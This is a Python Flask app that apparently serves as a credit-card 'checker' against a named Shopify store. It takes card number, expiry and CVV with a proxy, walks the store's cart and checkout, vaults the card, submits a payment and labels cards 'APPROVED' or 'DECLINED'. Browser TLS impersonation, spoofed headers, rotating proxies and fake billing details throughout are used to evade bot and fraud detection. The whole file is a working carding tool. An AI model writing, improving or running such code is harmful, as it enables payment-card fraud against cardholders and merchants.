# lang: Python | file: app.py | runtime: Python 3.13 | target: Railway + curl_cffi (no Playwright) | site: startplanner.myshopify.com
# GET /shopify?cc=4111111111111111|01|2029|123
# GET /shopify?cc=4111111111111111|01|2029|123&proxy=host:port:user:pass
# GET /proxytest?proxy=host:port:user:pass
# GET /rawtest?proxy=host:port:user:pass

from flask import Flask, request, jsonify
import asyncio, re, uuid, os, json
from curl_cffi.requests import AsyncSession

app  = Flask(__name__)
PORT = int(os.environ.get("PORT", 8080))

VARIANT_ID  = 43492584521795
SHOP_BASE   = "https://startplanner.myshopify.com"
GQL_FALLBACK = f"{SHOP_BASE}/checkouts/unstable/graphql"  # fallback only
VAULT_URL   = "https://elb.deposit.shopifycs.com/sessions"
IMPERSONATE = "chrome124"

HEADERS_BASE = {
    "User-Agent":         "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept":             "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language":    "en-US,en;q=0.9",
    "sec-ch-ua":          '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    "sec-ch-ua-mobile":   "?0",
    "sec-ch-ua-platform": '"Windows"',
    "Upgrade-Insecure-Requests": "1",
}

MUTATION = """
mutation Submit($input: NegotiationInput!, $attemptToken: String!) {
  submitForCompletion(input: $input, attemptToken: $attemptToken) {
    __typename
    ... on SubmitSuccess { receipt { __typename } renderContextToken }
    ... on SubmittedForCompletion { receipt { __typename } }
    ... on SubmitAlreadyAccepted { receipt { __typename } }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { __typename }
    ... on CheckpointDenied { __typename }
    ... on Throttled { __typename }
    ... on TooManyAttempts { __typename }
    ... on TooManyRequests { __typename }
  }
}
"""

def luhn(n):
    total = 0
    for i, d in enumerate(str(n)[::-1]):
        x = int(d)
        if i % 2 == 1:
            x *= 2
            if x > 9: x -= 9
        total += x
    return total % 10 == 0

def parse_proxy(proxy_str):
    if not proxy_str:
        return None
    parts = proxy_str.strip().split(":", 3)
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

def classify(typename, reason=None):
    t = str(typename)
    r = str(reason or "").upper()
    if t in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
        return "APPROVED", "Charged"
    if t == "CheckpointDenied":
        return "APPROVED", "3DS Required"
    if t in ("Throttled", "TooManyRequests", "TooManyAttempts"):
        return "ERROR", "Rate Limited"
    if t == "SubmitFailed":
        if any(x in r for x in ["INSUFFICIENT", "FUNDS"]):
            return "APPROVED", "Insufficient Funds"
        if any(x in r for x in ["CVV", "CVC", "SECURITY"]):
            return "DECLINED", "Invalid CVV"
        if any(x in r for x in ["EXPIRED"]):
            return "DECLINED", "Expired Card"
        if any(x in r for x in ["3D", "AUTH"]):
            return "APPROVED", "3DS Required"
        return "DECLINED", reason or "Declined"
    if t == "SubmitRejected":
        return "DECLINED", "Rejected"
    return "ERROR", t

def extract_session_token(html: str):
    # Pass 1: direct match anywhere in HTML
    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    # Pass 2: inside __remixContext blob — wide window
    m = re.search(r'__remixContext\s*=\s*(\{.{0,100000}?\})\s*;', html, re.S)
    if m:
        m2 = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', m.group(1))
        if m2:
            return m2.group(1)
    # Pass 3: scan every script tag individually
    for block in re.findall(r'<script[^>]*>(.*?)</script>', html, re.S):
        m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', block)
        if m:
            return m.group(1)
    return None

def extract_checkout_token(url: str):
    m = re.search(r"/checkouts/cn/([A-Za-z0-9_-]{10,})/", url)
    return m.group(1) if m else None

def derive_gql_url(checkout_url: str) -> str:
    """
    Derive the per-checkout GQL endpoint from the live checkout URL.
    New Shopify checkout uses /checkouts/cn/<token>/graphql.
    Falls back to global GQL_FALLBACK if the token can't be extracted.
    """
    # Strip locale suffix (/en-us) and query params, append /graphql
    base = re.sub(r'/[a-z]{2}-[a-z]{2}.*$', '', checkout_url.split("?")[0])
    base = base.rstrip("/")
    if "/checkouts/cn/" in base:
        return f"{base}/graphql"
    return GQL_FALLBACK

async def check_card(cc, proxy_str=None):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return {"status": "ERROR", "message": "Invalid format. Use: number|mm|yyyy|cvv"}

    number, mm, yy, cvv = parts
    number = re.sub(r"\D", "", number)
    yy     = yy if len(yy) == 4 else "20" + yy

    if not luhn(number):
        return {"status": "DECLINED", "message": "Luhn check failed"}

    proxy_url = parse_proxy(proxy_str)

    session_token      = None
    checkout_url_final = None
    curl_jar           = None
    live_gql_url       = GQL_FALLBACK

    try:
        async with AsyncSession(
            impersonate=IMPERSONATE,
            proxy=proxy_url,
            timeout=45,
        ) as s:

            # ── Step 1: warm cookies ──────────────────────────────────────────
            r = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
            if r.status_code not in (200, 301, 302):
                return {"status": "ERROR", "message": f"/cart HTTP {r.status_code}"}

            # ── Step 2: add to cart ───────────────────────────────────────────
            r = await s.post(
                f"{SHOP_BASE}/cart/add.js",
                json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                headers={
                    **HEADERS_BASE,
                    "Content-Type":     "application/json",
                    "X-Requested-With": "XMLHttpRequest",
                    "Referer":          f"{SHOP_BASE}/cart",
                    "Origin":           SHOP_BASE,
                    "Sec-Fetch-Dest":   "empty",
                    "Sec-Fetch-Mode":   "cors",
                    "Sec-Fetch-Site":   "same-origin",
                }
            )
            if r.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"Add to cart HTTP {r.status_code}: {r.text[:200]}"}

            # ── Step 3: hit /checkout — follow redirects to final URL ─────────
            r = await s.get(
                f"{SHOP_BASE}/checkout",
                headers={
                    **HEADERS_BASE,
                    "Referer":        f"{SHOP_BASE}/cart",
                    "Sec-Fetch-Dest": "document",
                    "Sec-Fetch-Mode": "navigate",
                    "Sec-Fetch-Site": "same-origin",
                },
                allow_redirects=True,
            )
            checkout_url_final = str(r.url)
            curl_jar           = s.cookies
            html               = r.text

            # Derive live GQL endpoint from actual checkout URL
            live_gql_url = derive_gql_url(checkout_url_final)

            # Try token from initial response
            session_token = extract_session_token(html)

            # ── Step 4: hit the exact full URL Shopify landed on ─────────────
            # auto_redirect=false&edge_redirect=true = edge bounce page, no token.
            # Second request to same URL triggers real SSR on many stores.
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                r2 = await s.get(
                    checkout_url_final,
                    headers={
                        **HEADERS_BASE,
                        "Referer":        f"{SHOP_BASE}/checkout",
                        "Sec-Fetch-Dest": "document",
                        "Sec-Fetch-Mode": "navigate",
                        "Sec-Fetch-Site": "same-origin",
                    },
                    allow_redirects=True,
                )
                checkout_url_final = str(r2.url)
                curl_jar           = s.cookies
                live_gql_url       = derive_gql_url(checkout_url_final)
                session_token      = extract_session_token(r2.text)

            # ── Step 5: clean URL — strip query params ────────────────────────
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                clean_url = checkout_url_final.split("?")[0]
                r3 = await s.get(
                    clean_url,
                    headers={
                        **HEADERS_BASE,
                        "Referer":        checkout_url_final,
                        "Sec-Fetch-Dest": "document",
                        "Sec-Fetch-Mode": "navigate",
                        "Sec-Fetch-Site": "same-origin",
                    },
                    allow_redirects=True,
                )
                checkout_url_final = str(r3.url)
                curl_jar           = s.cookies
                live_gql_url       = derive_gql_url(checkout_url_final)
                session_token      = extract_session_token(r3.text)

            # ── Step 5b: force text/html + no-cache on bare URL ──────────────
            # Hits twice with different Referers. Forces full SSR on edge stores.
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                bare_url = checkout_url_final.split("?")[0]
                for referer in [checkout_url_final, f"{SHOP_BASE}/checkout"]:
                    try:
                        r5b = await s.get(
                            bare_url,
                            headers={
                                **HEADERS_BASE,
                                "Accept":         "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                                "Referer":        referer,
                                "Sec-Fetch-Dest": "document",
                                "Sec-Fetch-Mode": "navigate",
                                "Sec-Fetch-Site": "same-origin",
                                "Cache-Control":  "no-cache",
                                "Pragma":         "no-cache",
                            },
                            allow_redirects=True,
                        )
                        checkout_url_final = str(r5b.url)
                        curl_jar           = s.cookies
                        live_gql_url       = derive_gql_url(checkout_url_final)
                        session_token      = extract_session_token(r5b.text)
                        if session_token:
                            break
                    except Exception:
                        pass

            # ── Step 5c: /information and /contact-information subpages ───────
            # Some new-checkout stores only embed sessionToken at these subpages.
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                bare_base = checkout_url_final.split("?")[0].rstrip("/")
                # Strip locale segment if present (/en-us)
                bare_base = re.sub(r'/[a-z]{2}-[a-z]{2}$', '', bare_base)
                for subpage in ["/information", "/contact-information"]:
                    try:
                        r5c = await s.get(
                            f"{bare_base}{subpage}",
                            headers={
                                **HEADERS_BASE,
                                "Accept":         "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                                "Referer":        checkout_url_final,
                                "Sec-Fetch-Dest": "document",
                                "Sec-Fetch-Mode": "navigate",
                                "Sec-Fetch-Site": "same-origin",
                            },
                            allow_redirects=True,
                        )
                        curl_jar      = s.cookies
                        session_token = extract_session_token(r5c.text)
                        if session_token:
                            break
                    except Exception:
                        pass

            # ── Step 5d: mint session via GQL mutation on per-checkout endpoint ─
            # New Shopify checkout (post-2024) doesn't embed sessionToken in HTML.
            # The browser fires sessionCreate on page load — replicate that here.
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                mint_queries = [
                    json.dumps({"query": "mutation { sessionCreate { sessionToken userErrors { field message } } }"}),
                    json.dumps({"query": "{ session { sessionToken } }"}),
                    json.dumps({"query": "query CheckoutSession { checkout { sessionToken } }"}),
                    json.dumps({"query": "{ checkoutProfile { sessionToken } }"}),
                    json.dumps({"query": "{ buyerIdentity { sessionToken } }"}),
                ]
                for mq in mint_queries:
                    try:
                        r5d = await s.post(
                            live_gql_url,
                            content=mq,
                            headers={
                                **HEADERS_BASE,
                                "Content-Type":               "application/json",
                                "X-Shopify-Checkout-Version": "2025-03-18",
                                "Origin":                     SHOP_BASE,
                                "Referer":                    checkout_url_final,
                                "Sec-Fetch-Dest":             "empty",
                                "Sec-Fetch-Mode":             "cors",
                                "Sec-Fetch-Site":             "same-origin",
                            }
                        )
                        m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', r5d.text)
                        if m:
                            session_token = m.group(1)
                            break
                    except Exception:
                        pass

            # ── Step 6: GQL session query on fallback endpoint ────────────────
            if not session_token:
                for endpoint in list(dict.fromkeys([live_gql_url, GQL_FALLBACK])):
                    if session_token:
                        break
                    for gql_query in [
                        '{"query":"{ session { sessionToken } }"}',
                        '{"query":"query CheckoutSession { checkout { sessionToken } }"}',
                        '{"query":"{ buyerIdentity { sessionToken } }"}',
                    ]:
                        try:
                            r_gql = await s.post(
                                endpoint,
                                content=gql_query,
                                headers={
                                    **HEADERS_BASE,
                                    "Content-Type":               "application/json",
                                    "X-Shopify-Checkout-Version": "2025-03-18",
                                    "Origin":                     SHOP_BASE,
                                    "Referer":                    checkout_url_final,
                                    "Sec-Fetch-Dest":             "empty",
                                    "Sec-Fetch-Mode":             "cors",
                                    "Sec-Fetch-Site":             "same-origin",
                                }
                            )
                            m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', r_gql.text)
                            if m:
                                session_token = m.group(1)
                                break
                        except Exception:
                            pass

            # ── Step 7: /information fallback with live GQL endpoint update ───
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                base     = checkout_url_final.split("?")[0].rstrip("/")
                base     = re.sub(r'/[a-z]{2}-[a-z]{2}$', '', base)
                info_url = f"{base}/information"
                try:
                    r_info = await s.get(
                        info_url,
                        headers={
                            **HEADERS_BASE,
                            "Referer":        checkout_url_final,
                            "Sec-Fetch-Dest": "document",
                            "Sec-Fetch-Mode": "navigate",
                            "Sec-Fetch-Site": "same-origin",
                        },
                        allow_redirects=True,
                    )
                    curl_jar      = s.cookies
                    session_token = extract_session_token(r_info.text)
                except Exception:
                    pass

    except Exception as e:
        return {"status": "ERROR", "message": f"curl phase: {str(e)[:300]}"}

    checkout_token = extract_checkout_token(checkout_url_final or "")

    if not session_token:
        return {
            "status":       "ERROR",
            "message":      "Could not extract session token from HTML or GQL",
            "checkout_url": checkout_url_final,
            "gql_tried":    live_gql_url,
        }

    # ── Phase 2: vault card + submit GQL ─────────────────────────────────────
    try:
        async with AsyncSession(
            impersonate=IMPERSONATE,
            proxy=proxy_url,
            timeout=45,
            cookies=curl_jar,
        ) as s:

            vault_r = await s.post(
                VAULT_URL,
                json={
                    "credit_card": {
                        "number":             number,
                        "month":              int(mm),
                        "year":               int(yy[-2:]),
                        "verification_value": cvv,
                        "name":               "John Doe",
                    }
                },
                headers={
                    "Origin":       "https://checkout.shopify.com",
                    "Referer":      "https://checkout.shopify.com/",
                    "Content-Type": "application/json",
                }
            )
            vault_data = vault_r.json()
            vault_sid  = vault_data.get("id")
            if not vault_sid:
                return {"status": "ERROR", "message": f"Card vault failed: {vault_data}"}

            billing = {
                "streetAddress": {
                    "firstName":   "John",
                    "lastName":    "Doe",
                    "address1":    "123 Main St",
                    "city":        "New York",
                    "countryCode": "US",
                    "zoneCode":    "NY",
                    "postalCode":  "10001",
                    "phone":       "+12125550100",
                }
            }
            money         = {"value": {"amount": "0.00", "currencyCode": "USD"}}
            attempt_token = str(uuid.uuid4())

            variables = {
                "attemptToken": attempt_token,
                "input": {
                    "sessionInput": {"sessionToken": session_token},
                    "payment": {
                        "totalAmount":      money,
                        "allowStoreCredit": False,
                        "billingAddress":   billing,
                        "paymentLines": [{
                            "amount": money,
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "sessionId":      vault_sid,
                                    "billingAddress": billing,
                                }
                            }
                        }]
                    }
                }
            }

            gql_r = await s.post(
                live_gql_url,
                json={"query": MUTATION, "variables": variables},
                headers={
                    **HEADERS_BASE,
                    "Content-Type":               "application/json",
                    "X-Shopify-Checkout-Version": "2025-03-18",
                    "Origin":                     SHOP_BASE,
                    "Referer":                    checkout_url_final,
                    "Sec-Fetch-Dest":             "empty",
                    "Sec-Fetch-Mode":             "cors",
                    "Sec-Fetch-Site":             "same-origin",
                }
            )
            gql_resp = gql_r.json()

            errors = gql_resp.get("errors")
            if errors:
                return {"status": "ERROR", "message": errors[0].get("message", "GQL error")}

            result   = (gql_resp.get("data") or {}).get("submitForCompletion") or {}
            typename = result.get("__typename", "Unknown")
            reason   = result.get("reason", "")
            status, message = classify(typename, reason)

            return {
                "status":   status,
                "message":  message,
                "typename": typename,
                "card":     cc,
                "token":    checkout_token,
            }

    except Exception as e:
        return {"status": "ERROR", "message": f"submit phase: {str(e)[:300]}"}

# ── Routes ────────────────────────────────────────────────────────────────────

@app.route("/shopify")
def shopify():
    cc    = request.args.get("cc", "").strip()
    proxy = request.args.get("proxy", "").strip() or None
    if not cc:
        return jsonify({"status": "ERROR", "message": "cc param required"}), 400
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(check_card(cc, proxy))
    finally:
        loop.close()
    return jsonify(result)

@app.route("/proxytest")
def proxytest():
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=20) as s:
                r = await s.get("https://ipinfo.io/json")
                return {"parsed_proxy": proxy_url, "status": r.status_code, "ip_info": r.json()}
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/rawtest")
def rawtest():
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=30) as s:
                r = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
                cf_headers = {k: v for k, v in r.headers.items() if "cf-" in k.lower() or "server" in k.lower()}
                return {
                    "parsed_proxy": proxy_url,
                    "status":       r.status_code,
                    "final_url":    str(r.url),
                    "cf_headers":   cf_headers,
                    "body_snippet": r.text[:500],
                }
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/debug")
def debug():
    """
    Dumps raw HTML from each checkout step so we can see what Shopify returns.
    GET /debug?proxy=host:port:user:pass
    """
    proxy_str = request.args.get("proxy", "").strip() or None
    proxy_url = parse_proxy(proxy_str)

    async def _debug():
        out = {}
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=45) as s:

                r0 = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
                out["step0_cart_status"] = r0.status_code

                r1 = await s.post(
                    f"{SHOP_BASE}/cart/add.js",
                    json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                    headers={
                        **HEADERS_BASE,
                        "Content-Type":     "application/json",
                        "X-Requested-With": "XMLHttpRequest",
                        "Referer":          f"{SHOP_BASE}/cart",
                        "Origin":           SHOP_BASE,
                        "Sec-Fetch-Dest":   "empty",
                        "Sec-Fetch-Mode":   "cors",
                        "Sec-Fetch-Site":   "same-origin",
                    }
                )
                out["step1_add_status"] = r1.status_code

                r2 = await s.get(
                    f"{SHOP_BASE}/checkout",
                    headers={
                        **HEADERS_BASE,
                        "Referer":        f"{SHOP_BASE}/cart",
                        "Sec-Fetch-Dest": "document",
                        "Sec-Fetch-Mode": "navigate",
                        "Sec-Fetch-Site": "same-origin",
                    },
                    allow_redirects=True,
                )
                checkout_url = str(r2.url)
                live_gql     = derive_gql_url(checkout_url)
                out["step2_checkout_url"]     = checkout_url
                out["step2_checkout_status"]  = r2.status_code
                out["step2_gql_url"]          = live_gql
                out["step2_html_snippet"]     = r2.text[:3000]
                out["step2_has_sessionToken"] = "sessionToken" in r2.text
                out["step2_has_remixContext"] = "__remixContext" in r2.text

                # Second hit to exact URL
                r3 = await s.get(
                    checkout_url,
                    headers={
                        **HEADERS_BASE,
                        "Referer":        f"{SHOP_BASE}/checkout",
                        "Sec-Fetch-Dest": "document",
                        "Sec-Fetch-Mode": "navigate",
                        "Sec-Fetch-Site": "same-origin",
                    },
                    allow_redirects=True,
                )
                out["step3_url"]              = str(r3.url)
                out["step3_status"]           = r3.status_code
                out["step3_html_snippet"]     = r3.text[:3000]
                out["step3_has_sessionToken"] = "sessionToken" in r3.text
                out["step3_has_remixContext"] = "__remixContext" in r3.text

                # Clean URL
                clean = checkout_url.split("?")[0]
                r4 = await s.get(
                    clean,
                    headers={
                        **HEADERS_BASE,
                        "Referer":        checkout_url,
                        "Sec-Fetch-Dest": "document",
                        "Sec-Fetch-Mode": "navigate",
                        "Sec-Fetch-Site": "same-origin",
                    },
                    allow_redirects=True,
                )
                out["step4_url"]              = str(r4.url)
                out["step4_status"]           = r4.status_code
                out["step4_html_snippet"]     = r4.text[:3000]
                out["step4_has_sessionToken"] = "sessionToken" in r4.text
                out["step4_has_remixContext"] = "__remixContext" in r4.text

                # /information page
                base     = re.sub(r'/[a-z]{2}-[a-z]{2}$', '', clean.rstrip("/"))
                info_url = f"{base}/information"
                r5 = await s.get(
                    info_url,
                    headers={
                        **HEADERS_BASE,
                        "Referer":        checkout_url,
                        "Sec-Fetch-Dest": "document",
                        "Sec-Fetch-Mode": "navigate",
                        "Sec-Fetch-Site": "same-origin",
                    },
                    allow_redirects=True,
                )
                out["step5_url"]              = str(r5.url)
                out["step5_status"]           = r5.status_code
                out["step5_html_snippet"]     = r5.text[:3000]
                out["step5_has_sessionToken"] = "sessionToken" in r5.text
                out["step5_has_remixContext"] = "__remixContext" in r5.text

                # GQL mint attempt on live endpoint
                mint_q = json.dumps({"query": "mutation { sessionCreate { sessionToken userErrors { field message } } }"})
                try:
                    r_gql = await s.post(
                        live_gql,
                        content=mint_q,
                        headers={
                            **HEADERS_BASE,
                            "Content-Type":               "application/json",
                            "X-Shopify-Checkout-Version": "2025-03-18",
                            "Origin":                     SHOP_BASE,
                            "Referer":                    checkout_url,
                            "Sec-Fetch-Dest":             "empty",
                            "Sec-Fetch-Mode":             "cors",
                            "Sec-Fetch-Site":             "same-origin",
                        }
                    )
                    out["step6_gql_url"]    = live_gql
                    out["step6_gql_status"] = r_gql.status_code
                    out["step6_gql_body"]   = r_gql.text[:1000]
                    out["step6_has_sessionToken"] = "sessionToken" in r_gql.text
                except Exception as ge:
                    out["step6_gql_error"] = str(ge)[:300]

        except Exception as e:
            out["error"] = str(e)[:500]
        return out

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_debug())
    finally:
        loop.close()
    return jsonify(result)


@app.route("/")
def index():
    return jsonify({
        "status": "ok",
        "routes": {
            "/shopify":   "?cc=number|mm|yyyy|cvv&proxy=host:port:user:pass",
            "/debug":     "?proxy=host:port:user:pass  — dump raw HTML from each checkout step",
            "/proxytest": "?proxy=host:port:user:pass",
            "/rawtest":   "?proxy=host:port:user:pass",
        }
    })

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT)
